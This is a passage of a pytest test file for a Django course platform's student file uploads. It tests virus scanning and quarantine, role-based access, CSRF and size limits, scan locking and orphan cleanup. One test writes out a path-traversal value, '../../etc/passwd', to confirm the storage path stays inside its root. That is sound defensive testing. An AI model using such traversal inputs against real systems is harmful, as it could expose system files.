            r = client_for(user).get(f"{BASE}submission-files/{uploaded.pk}/download/")
            assert r.status_code == 409 and r.json()["error"]["code"] == "file_not_available"
    assert AuditLog.objects.filter(action="submission_file.download", outcome="DENIED",
                                   object_id=str(uploaded.pk)).count() == 2
    assert not AuditLog.objects.filter(action="submission_file.download", outcome="SUCCESS").exists()
    assert sum(getattr(rec, "event", "") == "upload.clean_without_file" and rec.file_id == str(uploaded.pk)
               for rec in caplog.records) == 2
    assert (upload_env / "files" / str(uploaded.storage_name)).exists()  # still waiting for a real scan


def test_promotion_rolled_back_is_completed_by_the_next_scan(world, uploaded, client_for, upload_env, monkeypatch):
    """The file was moved to clean/ but the row update failed: the row stays PENDING, the next scan finds the file in
    clean/ and finishes the job."""
    from apps.audit import services as audit_services

    real_record = audit_services.record

    def failing_record(action, **kwargs):
        if action == "submission_file.scan_clean":
            raise RuntimeError("audit store down")
        return real_record(action, **kwargs)

    monkeypatch.setattr(audit_services, "record", failing_record)
    with pytest.raises(RuntimeError):
        scan(uploaded)
    uploaded.refresh_from_db()
    assert uploaded.scan_status == ScanStatus.PENDING
    assert (upload_env / "clean" / str(uploaded.storage_name)).exists()
    assert uploads.path_for(uploaded) == (upload_env / "clean" / str(uploaded.storage_name)).resolve()
    assert client_for(world.student).get(f"{BASE}submission-files/{uploaded.pk}/download/").status_code == 409
    monkeypatch.setattr(audit_services, "record", real_record)
    assert scan(uploaded) == "CLEAN"
    assert client_for(world.student).get(f"{BASE}submission-files/{uploaded.pk}/download/").status_code == 200


def test_infected_verdict_after_a_rolled_back_promotion_still_quarantines(world, assignment, client_for, upload_env):
    r = post_file(client_for(world.student), assignment, make_file("bad.pdf", pdf_bytes(b"% " + EICAR_MARKER)))
    row = SubmissionFile.objects.get(pk=r.json()["id"])
    uploads.promote(row)  # a stray earlier promotion (rolled back)
    assert scan(row) == "INFECTED"
    name = str(row.storage_name)
    assert (upload_env / "quarantine" / name).exists()
    assert not (upload_env / "clean" / name).exists() and not (upload_env / "files" / name).exists()


def test_scan_of_a_missing_file_keeps_the_row_pending(uploaded, upload_env):
    (upload_env / "files" / str(uploaded.storage_name)).unlink()
    with pytest.raises((ScannerUnavailable, OSError)):  # ClamdScanner turns the OSError into ScannerUnavailable
        scan(uploaded)
    uploaded.refresh_from_db()
    assert uploaded.scan_status == ScanStatus.PENDING


def test_promote_refuses_when_the_file_is_gone(uploaded, upload_env):
    (upload_env / "files" / str(uploaded.storage_name)).unlink()
    with pytest.raises(FileNotFoundError):
        uploads.promote(uploaded)


def test_scanner_outage_keeps_file_pending_and_undownloadable(world, uploaded, client_for):
    FakeScanner.outage = True
    with pytest.raises(ScannerUnavailable):
        scan(uploaded)
    uploaded.refresh_from_db()
    assert uploaded.scan_status == ScanStatus.PENDING and uploaded.scan_attempts == 1
    assert client_for(world.student).get(f"{BASE}submission-files/{uploaded.pk}/download/").status_code == 409
    denied = client_for(world.instructor_cs).get(f"{BASE}submission-files/{uploaded.pk}/download/")
    assert denied.status_code == 409 and denied.json()["error"]["code"] == "file_not_available"
    assert AuditLog.objects.filter(action="submission_file.download", outcome="DENIED").exists()
    FakeScanner.outage = False  # recovers on the next attempt
    assert scan(uploaded) == "CLEAN"
    uploaded.refresh_from_db()
    assert uploaded.scan_attempts == 2


def test_scan_is_idempotent_for_a_decided_file(uploaded):
    assert scan(uploaded) == "CLEAN"
    calls = FakeScanner.calls
    assert scan(uploaded) == "CLEAN"
    assert FakeScanner.calls == calls


def test_rescan_picks_up_old_pending_files(world, uploaded):
    assert enqueue_pending_scans(300) == 0  # too young
    backdate(datetime.timedelta(hours=1), pk=uploaded.pk)
    assert enqueue_pending_scans(300) == 1  # eager in tests: the scan ran
    uploaded.refresh_from_db()
    assert uploaded.scan_status == ScanStatus.CLEAN


def test_rescan_management_command(world, uploaded, capsys):
    from django.core.management import call_command

    backdate(datetime.timedelta(hours=1), pk=uploaded.pk)
    call_command("rescan_pending_uploads")
    assert "queued 1 scan(s)" in capsys.readouterr().out
    uploaded.refresh_from_db()
    assert uploaded.scan_status == ScanStatus.CLEAN


def test_path_for_stays_inside_the_root(uploaded, upload_env):
    assert uploads.path_for(uploaded).is_relative_to(upload_env.resolve())
    uploaded.storage_name = "../../etc/passwd"
    with pytest.raises(Exception):
        uploads.path_for(uploaded)


# --------------------------------------------------------------------------- access
def test_receipts_are_scoped(world, uploaded, client_for):
    own = client_for(world.student)
    r = own.get(f"{BASE}submission-files/{uploaded.pk}/")
    assert r.status_code == 200 and r.json()["id"] == str(uploaded.pk) and "student" not in r.json()
    mine = own.get(f"{BASE}assignments/{uploaded.assignment_id}/files/mine/")
    assert mine.status_code == 200 and [f["id"] for f in mine.json()] == [str(uploaded.pk)]
    staff = client_for(world.instructor_cs).get(f"{BASE}submission-files/{uploaded.pk}/")
    assert staff.status_code == 200 and staff.json()["student"] == {
        "id": str(world.student.pk), "full_name": world.student.full_name}


def test_mine_lists_newest_first(world, assignment, client_for):
    client = client_for(world.student)
    ids = [post_file(client, assignment).json()["id"] for _ in range(3)]
    listed = [f["id"] for f in client.get(f"{BASE}assignments/{assignment.pk}/files/mine/").json()]
    assert listed == ids[::-1]


def test_staff_list_is_paginated_and_scoped(world, uploaded, client_for):
    r = client_for(world.instructor_cs).get(f"{BASE}assignments/{uploaded.assignment_id}/files/")
    assert r.status_code == 200 and r.json()["count"] == 1
    row = r.json()["results"][0]
    assert row["id"] == str(uploaded.pk) and row["student"]["id"] == str(world.student.pk)
    assert client_for(world.hod_cs).get(f"{BASE}assignments/{uploaded.assignment_id}/files/").json()["count"] == 1
    assert client_for(world.instructor_math).get(
        f"{BASE}assignments/{uploaded.assignment_id}/files/").status_code == 404
    assert client_for(world.student).get(f"{BASE}assignments/{uploaded.assignment_id}/files/").status_code == 403


def test_other_student_and_other_instructor_get_404(world, uploaded, client_for):
    for user in (world.student_other, world.instructor_math):
        c = client_for(user)
        assert c.get(f"{BASE}submission-files/{uploaded.pk}/").status_code in (403, 404)
        assert c.get(f"{BASE}submission-files/{uploaded.pk}/download/").status_code in (403, 404)
    assert client_for(world.instructor_math).get(f"{BASE}submission-files/{uploaded.pk}/").status_code == 404
    assert client_for(world.student_other).get(f"{BASE}submission-files/{uploaded.pk}/").status_code == 404


def test_hod_can_read_and_download_a_clean_file(world, uploaded, client_for):
    scan(uploaded)
    hod = client_for(world.hod_cs)
    assert hod.get(f"{BASE}submission-files/{uploaded.pk}/").status_code == 200
    assert hod.get(f"{BASE}submission-files/{uploaded.pk}/download/").status_code == 200


def test_student_with_department_instructor_grant_gets_404_d25(world, client_for, db):
    math_assignment = Assignment.objects.create(
        offering=world.offering_math, title="Sheet", instructions="Solve.",
        due_at=timezone.now() + datetime.timedelta(days=3), max_score=Decimal("20"))
    r = post_file(client_for(world.student), math_assignment)
    assert r.status_code == 201, r.content
    row = SubmissionFile.objects.get(pk=r.json()["id"])
    scan(row)
    grant_role(user=world.student_other, role_code="INSTRUCTOR", scope_type=ScopeType.DEPARTMENT,
               scope_id=world.dept_math.pk, granted_by=world.registrar)
    other = client_for(world.student_other)  # still an ACTIVE student of the math offering
    assert other.get(f"{BASE}submission-files/{row.pk}/").status_code == 404
    assert other.get(f"{BASE}submission-files/{row.pk}/download/").status_code == 404
    assert other.get(f"{BASE}assignments/{math_assignment.pk}/files/").status_code == 404


def test_anonymous_is_401(world, uploaded, api_client):
    assert api_client.get(f"{BASE}submission-files/{uploaded.pk}/").status_code == 401
    assert api_client.get(f"{BASE}submission-files/{uploaded.pk}/download/").status_code == 401
    assert api_client.get(f"{BASE}assignments/{uploaded.assignment_id}/files/").status_code == 401
    assert api_client.post(f"{BASE}assignments/{uploaded.assignment_id}/files/", {}, format="multipart"
                           ).status_code == 401


@pytest.mark.parametrize("method", ["put", "patch", "delete"])
@pytest.mark.parametrize("path", ["assignments/{a}/files/", "assignments/{a}/files/mine/",
                                  "submission-files/{f}/", "submission-files/{f}/download/"])
def test_no_edit_or_delete_routes(world, uploaded, client_for, method, path):
    url = BASE + path.format(a=uploaded.assignment_id, f=uploaded.pk)
    assert getattr(client_for(world.student), method)(url).status_code == 405
    assert getattr(client_for(world.instructor_cs), method)(url).status_code == 405
    assert SubmissionFile.objects.filter(pk=uploaded.pk).exists()


def test_csrf_is_enforced_on_upload(world, assignment, csrf_client):
    from apps.core.testing import login

    login(csrf_client, world.student)
    r = post_file(csrf_client, assignment)
    assert r.status_code == 403 and r.json()["error"]["code"] == "csrf_failed"


def test_unknown_query_parameter_is_rejected(world, uploaded, client_for):
    r = client_for(world.instructor_cs).get(f"{BASE}assignments/{uploaded.assignment_id}/files/?student=1")
    assert r.status_code == 400


# --------------------------------------------------------------------------- body cap
def test_body_cap_is_raised_only_on_the_upload_route(settings, rf):
    from django.http import HttpResponse

    from apps.core.middleware import BodySizeLimitMiddleware

    mw = BodySizeLimitMiddleware(lambda request: HttpResponse("ok"))
    upload_body = str(10 * 1024 * 1024 + 128 * 1024)  # a 10 MiB file plus multipart framing (cap: +256 KiB)
    upload_path = f"/api/v1/assessment/assignments/{'0' * 8}-0000-0000-0000-{'0' * 12}/files/"
    assert mw(rf.post(upload_path, CONTENT_LENGTH=upload_body)).status_code == 200
    assert mw(rf.post(upload_path, CONTENT_LENGTH=str(settings.UPLOAD_MAX_REQUEST_BODY_BYTES + 1))).status_code == 413
    assert mw(rf.post("/api/v1/auth/login/", CONTENT_LENGTH=upload_body)).status_code == 413
    assert mw(rf.put(upload_path, CONTENT_LENGTH=upload_body)).status_code == 413  # only POST is exempt
    assert mw(rf.post(upload_path + "x/", CONTENT_LENGTH=upload_body)).status_code == 413


# --------------------------------------------------------------------------- request guards, locking, maintenance
def test_upload_without_bearer_is_401_before_the_body_is_read(world, assignment, client_for, monkeypatch):
    from apps.assessment import upload_handlers

    monkeypatch.setattr(upload_handlers.LimitedTemporaryFileUploadHandler, "receive_data_chunk",
                        lambda *a, **k: (_ for _ in ()).throw(AssertionError("body parsed")))
    client = client_for(world.student)
    client.credentials()  # drop the Authorization header, keep the cookies
    r = post_file(client, assignment)
    assert r.status_code == 401
    assert not SubmissionFile.objects.exists()


def test_upload_without_csrf_header_is_403_before_the_body_is_read(world, assignment, csrf_client, monkeypatch):
    from apps.assessment import upload_handlers
    from apps.core.testing import login

    monkeypatch.setattr(upload_handlers.LimitedTemporaryFileUploadHandler, "receive_data_chunk",
                        lambda *a, **k: (_ for _ in ()).throw(AssertionError("body parsed")))
    login(csrf_client, world.student)
    r = post_file(csrf_client, assignment)
    assert r.status_code == 403 and r.json()["error"]["code"] == "csrf_failed"


def test_download_does_not_answer_head(world, uploaded, client_for):
    scan(uploaded)
    client = client_for(world.student)
    assert client.get(f"{BASE}submission-files/{uploaded.pk}/download/").status_code == 200
    assert client.head(f"{BASE}submission-files/{uploaded.pk}/download/").status_code == 405


def test_scan_lock_stops_a_concurrent_scan_and_is_released(uploaded):
    cache.add(f"scan:{uploaded.pk}", 1, timeout=120)  # another worker is scanning this file
    assert scan(uploaded) == "LOCKED"
    assert FakeScanner.calls == 0
    cache.delete(f"scan:{uploaded.pk}")
    assert scan(uploaded) == "CLEAN"
    assert cache.add(f"scan:{uploaded.pk}", 1, timeout=1)  # released after the scan
    cache.delete(f"scan:{uploaded.pk}")


def test_lock_is_released_after_an_outage(uploaded):
    FakeScanner.outage = True
    with pytest.raises(ScannerUnavailable):
        scan(uploaded)
    assert cache.add(f"scan:{uploaded.pk}", 1, timeout=1)
    cache.delete(f"scan:{uploaded.pk}")


def test_outage_retries_with_backoff_only_when_asked(uploaded, monkeypatch):
    from unittest import mock

    FakeScanner.outage = True
    retry = mock.Mock(side_effect=RuntimeError("retry scheduled"))
    monkeypatch.setattr(scan_submission_file, "retry", retry)
    with pytest.raises(RuntimeError, match="retry scheduled"):
        scan_submission_file(str(uploaded.pk), str(uploaded.student_id))
    assert retry.call_args.kwargs["countdown"] == 60
    retry.reset_mock()
    with pytest.raises(ScannerUnavailable):
        scan_submission_file(str(uploaded.pk), str(uploaded.student_id), False)
    retry.assert_not_called()


def test_rescan_enqueues_non_retrying_tasks_that_expire(uploaded, monkeypatch):
    from unittest import mock

    backdate(datetime.timedelta(hours=1), pk=uploaded.pk)
    apply_async = mock.Mock()
    monkeypatch.setattr(scan_submission_file, "apply_async", apply_async)
    assert enqueue_pending_scans(300) == 1
    args, kwargs = apply_async.call_args
    assert args[0] == (str(uploaded.pk), str(uploaded.student_id), False)
    assert kwargs["expires"] == 540


def test_orphan_cleanup_moves_only_old_unrecorded_files_aside(uploaded, upload_env, caplog):
    import time
    import uuid

    old = time.time() - 7200
    kept_row_file = upload_env / "files" / str(uploaded.storage_name)
    os.utime(kept_row_file, (old, old))  # old, but it has a row
    orphan = upload_env / "files" / str(uuid.uuid4())
    orphan.write_bytes(b"x")
    os.utime(orphan, (old, old))
    recent = upload_env / "files" / str(uuid.uuid4())
    recent.write_bytes(b"x")
    stranger = upload_env / "files" / "not-a-uuid"
    stranger.write_bytes(b"x")
    os.utime(stranger, (old, old))
    quarantined = upload_env / "quarantine" / str(uuid.uuid4())
    quarantined.write_bytes(b"x")
    os.utime(quarantined, (old, old))
    part = upload_env / "tmp" / f"{uuid.uuid4()}.part"
    part.write_bytes(b"x")
    os.utime(part, (old, old))
    with caplog.at_level("WARNING", logger="securelearn.security"):
        result = uploads.cleanup_orphans(3600)
    assert result == {"moved": [orphan.name], "removed_parts": [part.name]}
    assert kept_row_file.exists() and recent.exists() and stranger.exists() and quarantined.exists()
    assert not orphan.exists() and not part.exists()
    kept_aside = upload_env / "orphans" / orphan.name  # moved, never deleted (a restored backup may lack the row)
    assert kept_aside.read_bytes() == b"x"
    if os.name != "nt":
        assert stat.S_IMODE(kept_aside.stat().st_mode) == 0o400
    events = [getattr(r, "event", "") for r in caplog.records]
    assert events.count("upload.orphan_moved") == 1 and events.count("upload.partial_removed") == 1


def test_maintenance_command_reports_orphans(uploaded, upload_env, capsys):
    import time
    import uuid

    from django.core.management import call_command

    orphan = upload_env / "files" / str(uuid.uuid4())
    orphan.write_bytes(b"x")
    os.utime(orphan, (time.time() - 7200, time.time() - 7200))
    call_command("rescan_pending_uploads")
    assert "moved 1 orphan file(s) to orphans/" in capsys.readouterr().out
    assert not orphan.exists() and (upload_env / "orphans" / orphan.name).exists()
    orphan.write_bytes(b"x")
    os.utime(orphan, (time.time() - 7200, time.time() - 7200))
    call_command("rescan_pending_uploads", "--no-cleanup")
    assert orphan.exists()


# --------------------------------------------------------------------------- privacy
def test_export_lists_file_metadata_and_erasure_redacts_the_name(world, uploaded):
    from apps.privacy.services import anonymise_user, build_export

    export = build_export(world.student)
    assert export["submission_files"][0]["sha256"] == uploaded.sha256
    assert export["submission_files"][0]["original_filename"] == "essay.pdf"
    assert "storage_name" not in export["submission_files"][0]
    anonymise_user(world.student)
    uploaded.refresh_from_db()
    assert uploaded.original_filename == "redacted"
    assert uploaded.sha256  # the record itself is kept
